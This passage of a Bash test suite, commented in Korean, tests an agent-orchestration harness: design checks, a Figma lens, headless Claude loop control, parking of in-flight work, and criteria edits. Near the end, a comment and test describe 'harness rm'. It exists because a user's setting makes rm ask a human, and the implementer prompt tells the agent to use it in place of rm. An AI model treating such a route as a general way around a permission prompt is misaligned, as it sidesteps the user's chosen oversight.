  for file in "$ROOT"/agents/harness-figma-*.md; do
    for server in ${servers//|/ }; do
      tool="mcp__${server//:/_}"
      grep -q "^tools:.*\b$tool\b" "$file" || fail "$(basename "$file") 의 tools 에 $tool 이 없다 (FIGMA_MCP_SERVERS 와 짝)"
    done
  done
}

# ── 기본 동작 점검 ─────────────────────────────────────────────────
enable_baseline_checks() {
  jq '.design.baselineChecks = [{id: "S1", title: "동시 수정 경합", ask: "동시에 고칠 수 있는가"},
                                {id: "S2", title: "멱등성", ask: "두 번 와도 한 번인가"}]' \
    .harness/project.json > p && mv p .harness/project.json
}

append_baseline_section() {  # append_baseline_section <doc> <S1 행> [S2 행]
  local doc="$1"; shift
  printf '\n## 기본 동작 점검\n\n| ID | 항목 | 판단 | 기능 | 방법·이유 |\n|---|---|---|---|---|\n' >> "$doc"
  printf '%s\n' "$@" >> "$doc"
}

test_design_new_prefills_baseline_rows() {
  enable_baseline_checks
  local doc
  doc="$(h design new calc)"
  assert_contains "$(cat "$doc")" "| S1 | 동시 수정 경합 |  |  |  |"
  assert_contains "$(cat "$doc")" "| S2 | 멱등성 |  |  |  |"
  assert_contains "$(h design check "$doc")" "기본 동작 S1 의 판단이 올바르지 않다: ''"
  assert_contains "$(h design criteria)" "- S1 동시 수정 경합: 동시에 고칠 수 있는가"
}

test_design_check_requires_every_baseline_item() {
  enable_baseline_checks
  write_design docs/design/calc.md "사람 결정: 없음"
  assert_contains "$(h design check docs/design/calc.md)" "절이 없다: ## 기본 동작 점검"
  append_baseline_section docs/design/calc.md "| S1 | 동시 수정 경합 | 반영 | calc-sub | 버전 컬럼으로 낙관적 락 |"
  assert_contains "$(h design check docs/design/calc.md)" "기본 동작 점검이 빠졌다: S2 멱등성"
}

test_design_check_validates_baseline_judgments() {
  enable_baseline_checks
  write_design docs/design/calc.md "사람 결정: 없음"
  append_baseline_section docs/design/calc.md \
    "| S1 | 동시 수정 경합 | 반영 | calc-div | 버전 컬럼 |" \
    "| S2 | 멱등성 | 해당 없음 |  |  |"
  local out
  out="$(h design check docs/design/calc.md)"
  assert_contains "$out" "기본 동작 S1 의 기능 'calc-div' 가 기능 분해에 없다"
  assert_contains "$out" "기본 동작 S2 를 해당 없음으로 둔 이유를 적는다"
}

test_baseline_human_decision_blocks_import_until_answered() {
  enable_baseline_checks
  write_design docs/design/calc.md "사람 결정: 없음"
  append_baseline_section docs/design/calc.md \
    "| S1 | 동시 수정 경합 | 사람 결정 필요 |  | 낙관적 락 · 비관적 락 |" \
    "| S2 | 멱등성 | 해당 없음 |  | 쓰기가 없는 계산 함수다 |"
  assert_contains "$(h design check docs/design/calc.md)" "S1 동시 수정 경합: 낙관적 락 · 비관적 락"
  assert_exit 1 h design import docs/design/calc.md
}

test_design_import_attaches_baseline_to_its_feature() {
  enable_baseline_checks
  write_design docs/design/calc.md "사람 결정: 없음"
  append_baseline_section docs/design/calc.md \
    "| S1 | 동시 수정 경합 | 반영 | calc-sub | 버전 컬럼으로 낙관적 락 |" \
    "| S2 | 멱등성 | 해당 없음 |  | 쓰기가 없는 계산 함수다 |"
  assert_exit 0 h design check docs/design/calc.md
  h design import docs/design/calc.md >/dev/null
  assert_eq "$(jq -c '.features[0].baseline' .harness/features.json)" '[{"id":"S1","title":"동시 수정 경합","how":"버전 컬럼으로 낙관적 락"}]'
  assert_eq "$(jq -r '.features[1] | has("baseline")' .harness/features.json)" "false" "(맡지 않은 기능에는 붙지 않는다)"
  assert_contains "$(h prompt implement calc-sub)" "- S1 동시 수정 경합: 버전 컬럼으로 낙관적 락"
  assert_contains "$(h review --context calc-sub)" "## 이 기능이 맡은 기본 동작"
}

test_design_table_keeps_empty_middle_cells() {
  write_design docs/design/calc.md "사람 결정: 없음"
  sed -i.bak 's/| v1.2 · 2026-09-01 |/|  |/' docs/design/calc.md && rm -f docs/design/calc.md.bak
  local out
  out="$(h design check docs/design/calc.md)"
  assert_contains "$out" "요구 원천 'docs/SRS.md' 에 판·날짜가 없다"
  [[ "$out" != *"종류가 올바르지 않다"* ]] || fail "빈 칸 때문에 뒤 칸이 앞으로 밀렸다: $out"
}

test_preset_baseline_items_are_well_formed() {
  local preset
  for preset in spring android nextjs; do
    jq -e '.design.baselineChecks | length > 0
           and all(.[]; (.id | test("^[A-Z][0-9]+$")) and (.title | length > 0) and (.ask | length > 0))
           and ((map(.id) | unique | length) == length)' "$ROOT/presets/$preset.json" >/dev/null \
      || fail "$preset 프리셋의 기본 동작 점검 항목 형식이 틀렸다"
  done
}

test_review_context_points_to_agreed_design() {
  write_design docs/design/calc.md "사람 결정: 없음"
  h design import docs/design/calc.md >/dev/null
  assert_contains "$(h review --context calc-sub)" "합의된 설계: docs/design/calc.md"
}

test_spring_design_criteria_are_common_and_backend() {
  jq '.preset = "spring"' .harness/project.json > p && mv p .harness/project.json
  local criteria
  criteria="$(h design criteria)"
  assert_contains "$criteria" "C1. 완성의 정의부터"
  assert_contains "$criteria" "B5. 메시지 브로커는 근거가 있을 때만"
  assert_eq "$(grep -c 'F1\.' <<<"$criteria" || true)" "0" "(Spring 에는 프론트엔드 기준이 없다)"
}

test_every_criterion_has_rule_reason_condition_and_check() {
  local file id missing
  for file in "$ROOT"/design/criteria/*.md; do
    while IFS= read -r id; do
      missing="$(awk -v h="$id" 'index($0, h) == 1 { on = 1; next } /^## / { on = 0 } on' "$file" \
        | grep -c -E '^- \*\*(규칙|이유|적용 조건|확인 방법):\*\*' || true)"
      [[ "$missing" -ge 4 ]] || fail "$(basename "$file") 의 '$id' 에 규칙·이유·적용 조건·확인 방법 중 빠진 것이 있다 ($missing/4)"
    done < <(grep -E '^## [A-Z][0-9]+\.' "$file")
  done
}

test_design_criteria_follow_preset_and_project() {
  assert_contains "$(h design criteria)" "C1. 완성의 정의부터"
  assert_eq "$(h design criteria | grep -c 'F1\.' || true)" "0" "(generic 에는 프론트엔드 기준이 없다)"
  jq '.preset = "nextjs"' .harness/project.json > p && mv p .harness/project.json
  assert_contains "$(h design criteria)" "F1. 데이터와 표현을 분리한다"
  mkdir -p docs && echo "# 우리 팀 기준" > docs/team-criteria.md
  jq '.design = {criteria: ["common.md", "frontend.md", "docs/team-criteria.md"]}' .harness/project.json > p && mv p .harness/project.json
  assert_contains "$(h design criteria)" "# 우리 팀 기준"
}

# ── Figma 렌즈 ──────────────────────────────────────────────────────
# fake_uimatch_bin <종료코드> → 가짜 uimatch. 받은 인자를 그 디렉터리의 args 에 남긴다.
fake_uimatch_bin() {
  local dir
  dir="$(mktemp -d)"
  printf '#!/usr/bin/env bash\nprintf "%%s\\n" "$@" > "%s/args"\nexit %s\n' "$dir" "$1" > "$dir/uimatch"
  chmod +x "$dir/uimatch"
  printf '%s\n' "$dir"
}

configure_figma() {
  jq '.figma = {fileKey: "KEY123", components: [
        {name: "button", node: "1-2", url: "http://localhost:6006/iframe.html?id=button", selector: "#root button"},
        {name: "card", node: "3-4", url: "http://localhost:6006/iframe.html?id=card"}]}' \
    .harness/project.json > p && mv p .harness/project.json
}

test_figma_is_off_without_components() {
  assert_contains "$(h figma)" "figma.components 가 비어 있다"
  assert_exit 0 h figma
}

test_figma_skips_without_engine_or_token() {
  configure_figma
  assert_contains "$(PATH="$(path_without_extras)" h figma)" "UIMatch 가 없다"
  local bin
  bin="$(fake_uimatch_bin 0)"
  assert_contains "$(PATH="$bin:$PATH" FIGMA_ACCESS_TOKEN= h figma)" "FIGMA_ACCESS_TOKEN 이 없다"
  assert_exit 0 env PATH="$bin:$PATH" FIGMA_ACCESS_TOKEN= bash "$HARNESS" figma
}

test_figma_passes_documented_arguments() {
  configure_figma
  local bin
  bin="$(fake_uimatch_bin 0)"
  assert_exit 0 env PATH="$bin:$PATH" FIGMA_ACCESS_TOKEN=figd_x bash "$HARNESS" figma button
  assert_eq "$(paste -sd ' ' "$bin/args")" "compare figma=KEY123:1-2 story=http://localhost:6006/iframe.html?id=button profile=component/strict outDir=$(project_root)/.harness/figma/button selector=#root button"
}

test_figma_fails_when_design_diverges() {
  configure_figma
  local bin
  bin="$(fake_uimatch_bin 1)"
  assert_exit 1 env PATH="$bin:$PATH" FIGMA_ACCESS_TOKEN=figd_x bash "$HARNESS" figma
  assert_exit 2 env PATH="$bin:$PATH" FIGMA_ACCESS_TOKEN=figd_x bash "$HARNESS" figma nothing
}

# ── loop 트리거 ─────────────────────────────────────────────────────
# fake_loop_claude <출력> [cut] → 가짜 claude. 모델 호출이면 그 디렉터리에 .called · args · prompt(stdin) ·
#   wait(백그라운드 대기 한도 환경 변수)를 남기고, 워크플로우가 끝난 것처럼 trace 에 loop-end 를 남긴다.
#   cut 이면 loop-end 를 남기지 않는다(끝나기 전에 끊긴 실행). 플러그인 목록 질문은 모델 호출로 세지 않는다.
fake_loop_claude() {
  local dir
  dir="$(mktemp -d)"
  cat > "$dir/claude" <<FAKE
#!/usr/bin/env bash
[[ "\$1 \$2" == "plugin list" ]] && { echo '[{"id":"agent-harness@agent-harness","scope":"user"}]'; exit 0; }
[[ "\$1 \$2" == "-p /usage" ]] && exit 1   # 사전 점검의 사용량 읽기 — 모델 호출이 아니다(구독이 아닌 것처럼 읽지 못한다)
touch "$dir/.called"
printf '%s\n' "\$@" > "$dir/args"
printf '%s\n' "\${CLAUDE_CODE_PRINT_BG_WAIT_CEILING_MS:-unset}" > "$dir/wait"
printf '%s\n' "\${HARNESS_LOOP:-unset}" > "$dir/loopenv"
cat > "$dir/prompt"
printf '%s\n' $(printf '%q' "$1")
[[ "${2:-}" == cut ]] || echo '{"ts":"2026-01-01T00:00:00Z","event":"loop-end","result":"all-done"}' >> .harness/trace.jsonl
FAKE
  chmod +x "$dir/claude"
  printf '%s\n' "$dir"
}

test_loop_run_skips_model_when_nothing_pending() {
  local bin
  bin="$(fake_loop_claude done)"
  assert_exit 0 env PATH="$bin:$PATH" bash "$HARNESS" loop run
  assert_eq "$(test -e "$bin/.called" && echo called || echo skipped)" "skipped" "(할 일이 없으면 토큰 0)"
}

# T30: 시험 주인을 기다리는 이의만 남았어도 할 일이다 — 루프가 바퀴 처음에 시험 주인을 띄운다. 사람을 기다리는 이의는 할 일이 아니다
test_loop_run_counts_dispute_waiting_for_owner_as_work() {
  add_disputable_feature x 2
  h feature start x >/dev/null
  h feature dispute x --reason "틀렸다" >/dev/null 2>&1
  assert_eq "$(status_of x)" "disputed"
  local bin
  bin="$(fake_loop_claude done)"
  env PATH="$bin:$PATH" bash "$HARNESS" loop run >/dev/null 2>&1
  assert_eq "$(test -e "$bin/.called" && echo called || echo skipped)" "called" "(시험 주인을 기다리는 이의)"
  jq '(.features[] | select(.id == "x") | .dispute.waitingFor) = "human"' .harness/features.json > f && mv f .harness/features.json
  bin="$(fake_loop_claude done)"
  assert_exit 0 env PATH="$bin:$PATH" bash "$HARNESS" loop run
  assert_eq "$(test -e "$bin/.called" && echo called || echo skipped)" "skipped" "(사람을 기다리는 이의만 남으면 모델을 부르지 않는다)"
}

test_loop_run_skips_model_when_preflight_fails() {
  add_feature a "첫째" 'true'
  echo stray > stray.txt
  local bin
  bin="$(fake_loop_claude done)"
  assert_exit 1 env PATH="$bin:$PATH" bash "$HARNESS" loop run
  assert_eq "$(test -e "$bin/.called" && echo called || echo skipped)" "skipped"
}

test_loop_run_invokes_headless_claude_with_workflow() {
  add_feature a "첫째" 'true'
  local bin
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"
  assert_exit 0 env PATH="$bin:$PATH" bash "$HARNESS" loop run --max 5 --parallel 2 --plugin-dir /opt/harness
  assert_contains "$(cat "$bin/prompt")" '"scriptPath": "'"$(project_root)"'/.harness/bin/feature-loop.js"'
  assert_contains "$(cat "$bin/prompt")" '{"maxIterations":5,"parallel":2,"agents":{"runner":"agent-harness:harness-runner"'
  assert_contains "$(paste -sd ' ' "$bin/args")" "-p --output-format json --permission-mode acceptEdits"
  assert_contains "$(paste -sd ' ' "$bin/args")" "--plugin-dir /opt/harness"
  assert_eq "$(ls .harness/runs/*.log | wc -l | tr -d ' ')" "1"
  assert_eq "$(jq -r 'select(.event == "loop-run") | .exitCode' .harness/trace.jsonl)" "0"
  assert_eq "$(test -e .harness/loop.lock && echo left || echo released)" "released"
}

# 문맥 예산 R8(docs/design/context-budget.md): 루프가 headless claude 의 자동 압축 창을 직접 넘긴다 — 서브 에이전트는 세션의 창을
#   물려받는다. 기본 1M, 빈 값이면 넘기지 않고(사용자 · 프로젝트 설정을 따른다), claudeArgs 에 직접 준 값이 있으면 그것만
test_loop_run_sets_auto_compact_window() {
  add_feature a "첫째" 'true'
  local bin args
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"
  env PATH="$bin:$PATH" bash "$HARNESS" loop run >/dev/null 2>&1
  assert_contains "$(paste -sd ' ' "$bin/args")" "--autocompact 1000000"
  jq '.loop.headless.autoCompactWindow = ""' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "창 비움"
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"
  env PATH="$bin:$PATH" bash "$HARNESS" loop run >/dev/null 2>&1
  assert_not_contains "$(paste -sd ' ' "$bin/args")" "--autocompact" "(빈 값이면 넘기지 않는다)"
  jq '.loop.headless.autoCompactWindow = 1000000 | .loop.headless.claudeArgs = ["--permission-mode", "acceptEdits", "--autocompact", "500k"]' \
    .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "직접 준 창"
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"
  env PATH="$bin:$PATH" bash "$HARNESS" loop run >/dev/null 2>&1
  args="$(paste -sd ' ' "$bin/args")"
  assert_contains "$args" "--autocompact 500k"
  assert_not_contains "$args" "1000000" "(직접 준 값을 덮지 않는다)"
}

# headless claude 는 워크플로우를 백그라운드로 돌리고 오래 남은 작업을 끊는다(현장 보고 J). 끝까지 기다리게 하고,
# 그래도 끝나지 못하면(loop-end 가 생기지 않으면) 종료 코드 0 이어도 실패로 남긴다.
test_loop_run_waits_for_workflow_and_fails_when_cut() {
  add_feature a "첫째" 'true'
  local bin
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"
  assert_exit 0 env PATH="$bin:$PATH" bash "$HARNESS" loop run
  assert_eq "$(cat "$bin/wait")" "0" "(기본은 워크플로우가 끝날 때까지 기다린다)"
  assert_eq "$(jq -r 'select(.event == "loop-run") | .finished' .harness/trace.jsonl)" "true"

  jq '.loop.headless.maxWaitMinutes = 30' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "대기 30분"
  assert_contains "$(h loop run --dry-run)" "CLAUDE_CODE_PRINT_BG_WAIT_CEILING_MS=1800000 claude -p"
  bin="$(fake_loop_claude 'Background tasks still running 10m after the last turn; stopping them.' cut)"
  assert_exit 1 env PATH="$bin:$PATH" bash "$HARNESS" loop run
  assert_eq "$(cat "$bin/wait")" "1800000"
  assert_eq "$(jq -r 'select(.event == "loop-run") | .finished' .harness/trace.jsonl | tail -n 1)" "false"
  assert_contains "$(cat .harness/runs/report.md)" "루프가 멈춤(interrupted): 워크플로우가 끝나기 전에 끊겼다"

  jq '.loop.headless.maxWaitMinutes = "오래"' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "틀린 값"
  assert_exit 3 h loop run --dry-run
}

# plugin_list_claude <plugin list --json 출력> → 플러그인 목록만 답하는 가짜 claude
plugin_list_claude() {
  local dir
  dir="$(mktemp -d)"
  printf '#!/usr/bin/env bash\n[[ "$1 $2" == "plugin list" ]] && { cat <<'"'"'OUT'"'"'\n%s\nOUT\nexit 0; }\nexit 1\n' "$1" > "$dir/claude"
  chmod +x "$dir/claude"
  printf '%s\n' "$dir"
}

# 플러그인이 켜져 있어도 다른 폴더에만 설치돼 있으면 정의가 실리지 않는다. 조용히 기본 에이전트로 돌지 않게 멈춘다(현장 보고 J).
test_preflight_stops_when_plugin_is_installed_only_elsewhere() {
  add_feature sub "빼기" 'true'
  local bin out
  bin="$(plugin_list_claude '[{"id":"agent-harness@agent-harness","scope":"local","projectPath":"/somewhere/else"}]')"
  out="$(PATH="$bin:$PATH" h feature preflight --json)"
  assert_eq "$(jq -r .ok <<<"$out")" "false"
  assert_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "claude plugin install agent-harness@agent-harness --scope project"
  assert_eq "$(jq -c .agents <<<"$out")" "{}"
  bin="$(plugin_list_claude '[{"id":"agent-harness@agent-harness","scope":"project","projectPath":"'"$(project_root)"'"}]')"
  assert_eq "$(PATH="$bin:$PATH" h feature preflight --json | jq -r '.agents.reviewer')" "agent-harness:harness-reviewer"
  bin="$(plugin_list_claude 'not json')"
  assert_eq "$(PATH="$bin:$PATH" h feature preflight --json | jq -r '.agents.reviewer')" "agent-harness:harness-reviewer" \
    "(목록을 읽지 못하면 예전처럼 켜짐 설정만 믿는다)"
}

test_help_shows_command_usage_without_running_it() {
  assert_contains "$(h help design)" "import 문서"
  assert_contains "$(h design import --help)" "harness design — 설계 단계."
  assert_exit 0 h design trace --help
  assert_contains "$(h help 2>&1)" "help [명령]"
  assert_exit 2 h help nope
}

# 멈춤 요청(loop stop)은 루프가 바퀴마다 부르는 tick 이 한 번 읽고 지운다 — 다음 실행에 남지 않는다
test_loop_stop_request_is_read_once_by_tick() {
  assert_contains "$(h loop stop 2>&1)" "loop run 이 돌고 있지 않다"
  assert_eq "$(h loop tick --json | jq -r .stopRequested)" "true"
  assert_eq "$(h loop tick --json | jq -r .stopRequested)" "false"
}

# 멈춤 요청을 받은 것이 보여야 한다 — 파일은 읽는 순간 지워져, 끝 점검이 도는 동안 무시된 것으로 보였다(현장 보고 V1)
test_loop_status_shows_that_the_stop_was_accepted() {
  printf '%s\n.harness/runs/x.log\n\n' "$$" > .harness/loop.lock
  h loop stop >/dev/null 2>&1
  assert_contains "$(h loop status)" "멈춤 요청: after-current — 루프가 다음 바퀴에 읽는다"
  h loop tick --json >/dev/null
  assert_eq "$(jq -r 'select(.event == "loop-stop") | .result' .harness/trace.jsonl)" "accepted"
  assert_contains "$(h loop status)" "멈춤: 요청을 받았다("
  assert_contains "$(h loop status)" "다음 기능은 시작하지 않는다"
  rm -f .harness/loop.lock
}

# sleeping_claude → 모델 호출이면 끝날 때까지 잠자는 가짜 claude (loop stop --now 가 끝낸다)
sleeping_claude() {
  local dir
  dir="$(mktemp -d)"
  cat > "$dir/claude" <<'FAKE'
#!/usr/bin/env bash
[[ "$1 $2" == "plugin list" ]] && { echo '[{"id":"agent-harness@agent-harness","scope":"user"}]'; exit 0; }
[[ "$1 $2" == "-p /usage" ]] && exit 1
cat > /dev/null
sleep 60
FAKE
  chmod +x "$dir/claude"
  printf '%s\n' "$dir"
}

lock_names_claude() { [[ -n "$(sed -n 3p .harness/loop.lock 2>/dev/null)" ]]; }   # loop run 이 claude 를 띄웠다

wait_until() {  # wait_until <초> <명령...> — 명령이 성공할 때까지 0.2초마다
  local tries=$(( $1 * 5 )); shift
  while (( tries-- > 0 )); do "$@" && return 0; sleep 0.2; done
  return 1
}

# 돌고 있는 루프를 바로 멈춘다(현장 보고 K: 사람이 프로세스를 찾아 죽여야 했다). 진행 중인 기능은 park 하고 보고서를 남긴다.
test_loop_stop_now_ends_running_loop_and_parks_in_flight() {
  use_ledger_mode
  add_feature x "엑스" 'true'
  add_feature y "와이" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start x >/dev/null; echo 'export const x = 1;' > src/x.js; h feature claim x --files src/x.js >/dev/null
  local bin pid code=0
  bin="$(sleeping_claude)"
  env PATH="$bin:$PATH" bash "$HARNESS" loop run --detach > detach.out 2>&1
  assert_contains "$(cat detach.out)" "떼어 띄웠다"
  # 기다림은 넉넉히(조건이 맞으면 바로 돌아온다) — Windows CI 에서 루프가 10초 안에 claude 를 띄우지 못해 실패했다(T32)
  wait_until 60 lock_names_claude || fail "loop run 이 claude 를 띄우지 않았다"
  assert_contains "$(h loop status)" "▶ 돌고 있다"
  assert_contains "$(h loop status)" "x pending 범위 1개"
  h loop stop --now >/dev/null 2>&1
  wait_until 60 test ! -e .harness/loop.lock || fail "loop run 이 끝나지 않았다"
  assert_eq "$(test -e src/x.js && echo left || echo parked)" "parked"
  assert_contains "$(cat .harness/parked/x.patch)" "+export const x = 1;"
  assert_contains "$(jq -r 'select(.event == "loop-end") | "\(.result) \(.reason)"' .harness/trace.jsonl | tail -n 1)" "stopped 사람이 멈췄다(loop stop --now) — 이어서 할 시도를 보관: x"
  # 끊긴 실행과 같이 이어 하기로 보관한다 — 다음 구현이 하던 일을 되살린다
  assert_eq "$(jq -r '.features[] | select(.id == "x") | .parked.reason' .harness/features.json)" "interrupted"
  assert_contains "$(h feature start x)" "실행이 끊겨 보관한 이 기능의 앞 시도"
  assert_eq "$(cat src/x.js)" "export const x = 1;"
  assert_contains "$(h loop status)" "⏹ 돌고 있지 않다"
  assert_eq "$(test -e .harness/runs/stop && echo left || echo cleared)" "cleared"
}

# 진행 중인 기능과 그 범위를 상태에 보인다. 범위 없이 진행 중이면 기록 때 트리의 기록 전 변경을 모두 가져간다(현장 보고 K).
test_status_lists_in_flight_features() {
  use_ledger_mode
  add_feature x "엑스" 'true'
  add_feature y "와이" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start x >/dev/null; echo 1 > src/x.js; h feature claim x --files src/x.js >/dev/null
  h feature start y >/dev/null
  local out
  out="$(h feature status)"
  assert_contains "$out" "  x	pending	범위 1개: src/x.js"
  assert_contains "$out" "  y	pending	⚠️ 범위 없음 — 기록할 때 트리의 기록 전 변경을 모두 가져간다"
  assert_eq "$(h feature status --json | jq -c '[.pending, (.inFlight | map(.id))]')" '[2,["x","y"]]'
}

# park 하기 전에 무엇이 되돌려지는지 본다. 통과한 다른 기능도 그 파일을 검증했으면 알린다(현장 보고 K).
test_park_dry_run_previews_without_changing() {
  use_ledger_mode
  add_feature done "통과" 'grep -q "const done" src/done.js'
  add_feature x "엑스" 'true'
  h feature preflight >/dev/null 2>&1
  echo 'export const done = 1;' > src/done.js
  pass_feature done
  h feature start x >/dev/null
  echo '// x 가 더함' >> src/done.js; echo 'export const x = 1;' > src/x.js
  h feature claim x --files src/done.js,src/x.js >/dev/null
  local out
  out="$(h feature park x --dry-run)"
  assert_contains "$out" "수정	src/done.js	+1 -0	⚠️ 통과한 done 도 이 파일을 검증했다"
  assert_contains "$out" "추가	src/x.js	+1 -0"
  assert_eq "$(test -e src/x.js && echo kept || echo removed)" "kept" "(미리 보기는 아무것도 바꾸지 않는다)"
  assert_eq "$(field_of x implementedUnder | jq -r .mode)" "sequential"
}

# 프로젝트 기준을 번호 그대로 고친다(현장 보고 K: 언어가 바뀌어 손으로 고쳤다). 이력은 프롬프트 밖 파일에 남는다.
test_criteria_edit_keeps_number_and_logs_history() {
  h criteria add --title "설정은 record 로" --rule "설정은 record 로 받는다" >/dev/null
  h criteria edit P1 --title "설정은 불변 객체로" --rule "Java 는 record, Kotlin 은 val 만 가진 data class" --reason "언어 변경" >/dev/null
  local md=.harness/criteria/project.md
  assert_contains "$(cat $md)" "## P1. 설정은 불변 객체로"
  assert_contains "$(cat $md)" "- **규칙:** Java 는 record, Kotlin 은 val 만 가진 data class"
  assert_contains "$(cat $md)" "- **이유:** 이 프로젝트에서 반려가 반복됐다." "(주지 않은 칸은 그대로)"
  assert_contains "$(cat .harness/criteria/history.txt)" "P1	title,rule	언어 변경"
  assert_exit 2 h criteria edit P1
  assert_exit 2 h criteria edit P9 --rule x
  add_feature a "에이" 'true'
  h feature start a >/dev/null
  assert_exit 2 h criteria edit P1 --rule y   # 진행 중인 기능이 있으면 루프 사이에 한다
}

# 결정이 바뀌어 통과한 기능의 요구가 달라졌다(현장 보고 K2). 통과 기록은 history 에 남기고 다시 열어 요구를 고친다.
test_reopen_passing_feature_for_changed_decision() {
  add_feature base "바탕" 'test -f src/base.js'
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  jq '(.features[] | select(.id == "sub")).dependsOn = ["base"]' .harness/features.json > f.tmp && mv f.tmp .harness/features.json
  git commit -qam "의존"
  echo 'export const base = 1;' > src/base.js
  pass_feature base
  assert_eq "$(status_of base)" "passing"
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  pass_feature sub
  assert_exit 2 h feature edit base --desc "새 바탕"   # 통과한 기능은 그대로는 고치지 않는다
  assert_exit 2 h feature reopen base                  # 이유가 필요하다
  local out
  out="$(h feature reopen base --reason "ADR-7 서버 언어 변경")"
  assert_contains "$out" "이 기능에 기대는 통과 기능: sub"
  assert_eq "$(status_of base)" "pending"
  assert_eq "$(field_of base passedAt)" "null"
  assert_eq "$(jq -r '.features[0].history[0].reason' .harness/features.json)" "ADR-7 서버 언어 변경"
  assert_contains "$(field_of base lastFailure)" "다시 열림 — ADR-7"
  assert_exit 0 h feature edit base --desc "새 바탕(Java)"
  assert_exit 2 h feature reopen base --reason "다시"   # 이제 통과한 기능이 아니다
}

# 한 스택을 두 언어로 쓰는 프리셋: language 로 그 언어의 층을 얹고 기준 문장에서 그 언어 줄만 남긴다(현장 보고 K3).
# 언어를 바꿀 때 overrides 를 손으로 걷어 내지 않는다.
test_language_layer_selects_values_and_criteria_lines() {
  jq '.preset = "spring"' .harness/project.json > p && mv p .harness/project.json
  assert_eq "$(h config -r '.source.extensions | join(",")')" "java,kt" "(고르지 않으면 두 언어를 함께 본다)"
  assert_contains "$(h review --criteria)" "(Java) Java 21 이면"
  assert_contains "$(h review --criteria)" "(Kotlin) \`@JvmInline value class\`"
  jq '.preset = "spring" | .language = "kotlin"' .harness/project.json > p && mv p .harness/project.json
  assert_eq "$(h config -r '.source.extensions | join(",")')" "kt"
  assert_eq "$(h config -r '.rules.forbiddenImports[0].files')" "*/domain/*.kt"
  assert_contains "$(h review --criteria)" "(Kotlin) \`@JvmInline value class\`"
  assert_not_contains "$(h review --criteria)" "(Java) Java 21 이면"
  jq '.rules.maxFileLines = 99' .harness/project.json > p && mv p .harness/project.json
  assert_eq "$(h config -r '.rules.maxFileLines')" "99" "(프로젝트 설정은 언어 층 위를 덮는다)"
  mkdir -p src/main/kotlin && printf 'class A {\n  fun one() = 1\n  override fun two(): Int = 2\n  private fun hidden() = 3\n  suspend fun three() {}\n}\n' > src/main/kotlin/A.kt
  jq '.rules.maxPublicMethods = 2' .harness/project.json > p && mv p .harness/project.json
  assert_contains "$(h check src/main/kotlin/A.kt 2>&1)" "public 메서드 3개 > 2"
  jq '.language = "rust"' .harness/project.json > p && mv p .harness/project.json
  assert_exit 3 h config '.language'
  jq '.preset = "generic" | .language = "kotlin"' .harness/project.json > p && mv p .harness/project.json
  assert_exit 3 h config '.language'   # 언어를 고르지 않는 프리셋
}

# 제목이 비슷한 기존 기준이 있으면 붙이지 않고 보여 준다(현장 보고 K4: 공통 기준과 겹치고 어긋나는 프로젝트 기준).
test_criteria_add_stops_on_similar_existing_criterion() {
  jq '.preset = "spring"' .harness/project.json > p && mv p .harness/project.json
  local out
  out="$(h criteria add --title "원시값 포장 · 일급 컬렉션" --rule "모든 값을 포장한다" 2>&1)"
  assert_contains "$out" "K5 원시 타입을 포장한다"
  assert_contains "$out" "K6 "
  assert_eq "$(test -e .harness/criteria/project.md && echo added || echo none)" "none" "(번호를 쓰지 않았다)"
  h criteria add --title "원시값 포장 · 일급 컬렉션" --rule "모든 값을 포장한다" --overrides K5 >/dev/null
  assert_contains "$(cat .harness/criteria/project.md)" "## P1. 원시값 포장 · 일급 컬렉션 (K5 보다 우선)"
  assert_contains "$(cat .harness/criteria/project.md)" "- **우선:** 이 프로젝트에서는 K5 대신 이 기준을 따른다"
  assert_contains "$(h review --criteria)" "## P1. 원시값 포장 · 일급 컬렉션 (K5 보다 우선)"
  assert_exit 2 h criteria add --title "x" --rule "y" --overrides Z9
  assert_exit 0 h criteria add --title "원시 타입 포장 예외" --rule "DTO 는 포장하지 않는다" --distinct
}

# 사용자 설정이 rm 을 사람에게 묻게 하면 루프의 구현자는 파일을 지울 수 없다(현장 보고 L2). harness rm 은 지운 것을
# .harness/runs/removed/ 로 옮겨 두어 언제든 되살린다. 프로젝트 밖 · .git · .harness 는 지우지 않는다.
test_harness_rm_moves_files_aside_and_refuses_unsafe_paths() {
  mkdir -p src/probe && echo 'probe' > src/probe/probe.test.ts
  local out removed
  out="$(h rm src/math.js src/probe)"
  assert_contains "$out" "🗑️ rm: src/math.js src/probe → .harness/runs/removed/"
  assert_eq "$(test -e src/math.js -o -e src/probe && echo left || echo gone)" "gone"
  removed="$(jq -r 'select(.event == "rm") | .to' .harness/trace.jsonl)"
  assert_eq "$(cat "$removed/src/math.js")" "export const add = (a, b) => a + b;" "(옮겨 두었다 — 되살릴 수 있다)"
  assert_eq "$(cat "$removed/src/probe/probe.test.ts")" "probe"
  assert_contains "$(git status --porcelain)" " D src/math.js" "(지운 것은 기능의 변경으로 잡힌다)"
  assert_not_contains "$(git status --porcelain --untracked-files=all)" ".harness/runs/removed" "(옮긴 곳은 변경이 아니다)"
  mv "$removed/src/math.js" src/math.js
  assert_eq "$(git status --porcelain -- src/math.js)" ""
  echo keep > keep.txt
  assert_exit 2 h rm keep.txt /etc/hosts      # 하나라도 안 되면 아무것도 옮기지 않는다
  assert_eq "$(cat keep.txt)" "keep"
  assert_exit 2 h rm ../outside
  assert_exit 2 h rm .git
  assert_exit 2 h rm .harness/project.json
  assert_exit 2 h rm src/no-such-file
  assert_exit 2 h rm
  add_feature a "에이" 'true'
  assert_contains "$(h prompt implement a)" "\`rm\` 대신 \`.harness/bin/harness rm 경로\` 를 쓴다"
}

# 빼는 글롭(!): nextjs 의 *.env* 가 예시 파일(.env.local.example)까지 승인 대상으로 잡았다(현장 보고 M)
test_exclusion_globs_keep_example_env_files_out_of_risk() {
